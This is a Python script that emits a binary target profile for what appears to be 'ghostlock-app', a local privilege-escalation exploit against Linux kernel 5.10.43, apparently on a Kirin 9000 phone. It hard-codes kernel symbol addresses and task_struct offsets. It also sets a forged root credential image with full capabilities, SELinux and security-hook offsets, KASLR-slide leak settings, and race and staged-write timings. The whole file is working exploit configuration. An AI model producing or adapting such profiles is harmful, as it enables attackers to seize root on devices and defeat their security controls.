#!/usr/bin/env python3
"""Emit ghostlock-app's v2 binary profile (profile.bin) for 5.10.43.

Wire format from src/core/profile/binary.cpp:
  u32 magic 0x0D000721 | u16 version 2 | u16 frontend 1 | u16 backend 1
  | u16 route | u16 release_len | (2 bytes reserved)
  release bytes | u16 section_count
  per section: u8 name_len, name, u32 entry_count
  per entry  : u8 key_len, key, u64 value (LE, two's complement for negatives)
"""
import struct

TEXT = 0xffffffc010000000
SYM = {
    'init_task': 0xffffffc0136f4980,
    'init_cred': 0xffffffc0137048d0,
    'root_task_group': 0xffffffc013d2d780,
    'selinux_state': 0xffffffc013ebb068,
    'selinux_blob_sizes': 0xffffffc012821088,
    'security_hook_heads': 0xffffffc0128209f8,
    'nfulnl_logger': 0xffffffc0136e8a60,
    'loggers': 0xffffffc0136e8988,
    'root_user': 0xffffffc013703728,
    'init_user_ns': 0xffffffc013703510,
    'init_groups': 0xffffffc013704978,
    'empty_zero_page': 0xffffffc013d27000,
    'random_table': 0xffffffc013b5e5e8,
}
BOOT_ID = SYM['random_table'] + 4 * 0x40 + 8
LOGGERS_0_1 = SYM['loggers'] + 8
O = lambda n: SYM[n] - TEXT                 # noqa: E731

SECTIONS = [
    ("meta", [
        ("kernel_major", 5),
        ("recommend_shizuku", 0),
        ("fallback_route", 0),
        ("safe_mode", 0),
    ]),
    ("task_struct", [
        ("prio", 0x124), ("normal_prio", 0x12c), ("sched_task_group", 0x2c0),
        ("pi_lock", 0x8d4), ("pi_waiters", 0x8e8), ("pi_top_task", 0x8f8),
        ("pi_blocked_on", 0x900), ("pid", 0x640), ("tgid", 0x644),
        ("atomic_flags", 0x608), ("real_cred", 0x7f8), ("cred", 0x800),
        ("comm", 0x810), ("tasks", 0x538), ("seccomp", 0x8b0),
    ]),
    ("cred", [
        ("copy_size", 168), ("usage_offset", 0), ("usage_value", 256),
        ("caps_offset", 40), ("caps_count", 5), ("caps_value", 2199023255551),
        ("ref_count", 3),
        ("ref0_offset", 128), ("ref1_offset", 136),
        ("ref2_offset", 144), ("ref3_offset", 152),
        ("ref0_image", SYM['root_user']), ("ref1_image", SYM['init_user_ns']),
        ("ref2_image", SYM['init_groups']), ("ref3_image", SYM['init_groups']),
    ]),
    ("offset", [
        ("init_task", O('init_task')), ("init_cred", O('init_cred')),
        ("empty_zero_page", O('empty_zero_page')),
        ("root_task_group", O('root_task_group')),
        ("selinux_enforcing", O('selinux_state')),
        ("selinux_blob_sizes", O('selinux_blob_sizes')),
        ("security_hook_heads", O('security_hook_heads')),
        ("slide_nfulnl_logger", O('nfulnl_logger')),
        ("slide_loggers_0_1", LOGGERS_0_1 - TEXT),
        ("slide_boot_id", BOOT_ID - TEXT),
    ]),
    ("kernel", [
        ("kernel_phys_load", 0x80000000),
        ("kernel_phys_offset", 0x80000000),
        ("kernelsnitch_collisions", 4),
        ("mm_struct_sz", 960),
    ]),
    ("execution.recommended_cpus", [("main", 4), ("consumer", 5)]),
    ("execution.heap", [
        ("prepare_max_attempts", 4), ("prepare_timeout_ms", 240000),
        ("kernelsnitch_timeout_ms", 60000),
    ]),
    ("execution.race", [
        ("route_wait_ms", 1000), ("route_done_timeout_ms", 300000),
        ("setup_settle_us", 50000), ("state_poll_interval_us", 1000),
    ]),
    ("execution.stages", [
        ("w1_attempts", 15), ("w1_settle_us", 100000),
        ("w1_scratch_repair_attempts", 3),
        ("w2_attempts", 15), ("w2_settle_us", 100000),
        ("w3_chain_rounds", 3), ("w3_attempts", 6), ("w3_settle_us", 50000),
    ]),
    ("execution.handoff", [
        ("pre_dispatch_settle_ms", 2000), ("module_poll_attempts", 30),
        ("module_poll_interval_ms", 100), ("enforce_poll_attempts", 200),
        ("enforce_poll_interval_ms", 100),
    ]),
    ("execution.consumer", [("max_calls", 1), ("burst_calls", 1)]),
    ("route.select_stack", [
        # compact_waiter picks the field table whose layout matches this
        # kernel's rt_mutex_waiter (tree 0x00 / pi_tree 0x18 / task 0x30 /
        # lock 0x38).  global_word = shift + 2 + off/8 and our fd_set sits
        # 0x30 bytes below the waiter, so shift = +4.
        ("waiter_shift", 4),
        ("compact_waiter", 1),
        ("enter_delay_us", 50000), ("timeout_us", 200000),
    ]),
]

RELEASE = b'5.10.43'
MAGIC, VERSION, FRONTEND, BACKEND, ROUTE = 0x0D000721, 2, 1, 1, 2  # 2=select_stack


def u64(v):
    return v & 0xFFFFFFFFFFFFFFFF


def build():
    out = bytearray()
    out += struct.pack('<IHHHHH', MAGIC, VERSION, FRONTEND, BACKEND, ROUTE,
                       len(RELEASE))
    out += b'\x00\x00'          # header is 16 bytes: 2 reserved bytes
    out += RELEASE
    out += struct.pack('<H', len(SECTIONS))
    for name, fields in SECTIONS:
        nb = name.encode()
        out += bytes([len(nb)]) + nb + struct.pack('<I', len(fields))
        for key, value in fields:
            kb = key.encode()
            out += bytes([len(kb)]) + kb + struct.pack('<Q', u64(value))
    return bytes(out)


def verify(blob):
    magic, ver, fe, be, route, rl = struct.unpack_from('<IHHHHH', blob, 0)
    assert (magic, ver, fe, be, route, rl) == (MAGIC, VERSION, 1, 1, 2, len(RELEASE))
    p = 16
    release = blob[p:p + rl].decode()
    p += rl
    nsec, = struct.unpack_from('<H', blob, p)
    p += 2
    total = 0
    names = []
    for _ in range(nsec):
        nl = blob[p]; p += 1
        nm = blob[p:p + nl].decode(); p += nl
        cnt, = struct.unpack_from('<I', blob, p); p += 4
        names.append((nm, cnt))
        for _ in range(cnt):
            kl = blob[p]; p += 1
            p += kl
            v, = struct.unpack_from('<Q', blob, p); p += 8
            total += 1
    assert p == len(blob), 'trailing bytes: %d != %d' % (p, len(blob))
    return release, names, total


def main():
    blob = build()
    path = r'E:\Kirin9000-43499\work\ghostlock-profile\profile.bin'
    open(path, 'wb').write(blob)
    release, names, total = verify(blob)
    print('profile.bin ->', path, len(blob), 'bytes')
    print('  release=%s sections=%d entries=%d' % (release, len(names), total))
    for nm, cnt in names:
        print('    %-32s %d' % (nm, cnt))


main()
